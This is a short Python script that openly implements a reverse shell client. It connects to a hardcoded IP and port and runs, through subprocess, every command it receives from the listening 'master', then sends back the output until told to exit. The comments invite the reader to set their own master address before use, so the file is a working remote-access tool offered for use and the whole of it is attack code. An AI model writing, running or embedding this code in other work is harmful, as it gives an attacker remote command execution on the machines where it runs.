import socket
import subprocess

# WARNING: This is a reverse shell client with hardcoded IP and port.
# Change these values to the actual master IP and port before use.
slave = socket.socket()
host = "192.168.1.175"  # This should be the master's IP
port = 8080  # This should match the master's listening port
slave.connect((host, port))

while True:
    command = slave.recv(1024).decode()

    # This 'if' block is specifically for handling the 'exit' command
    if command == "exit":
        slave.send("Exiting shell.".encode()) # Send confirmation
        break # This breaks out of the while loop, ending the slave's execution

    # For any command *other* than "exit", the code below executes
    output = "output:\n"
    try:
        output += subprocess.getoutput(command)
    except Exception as e:
        output += f"Error executing command: {e}"

    slave.send(output.encode())

slave.close()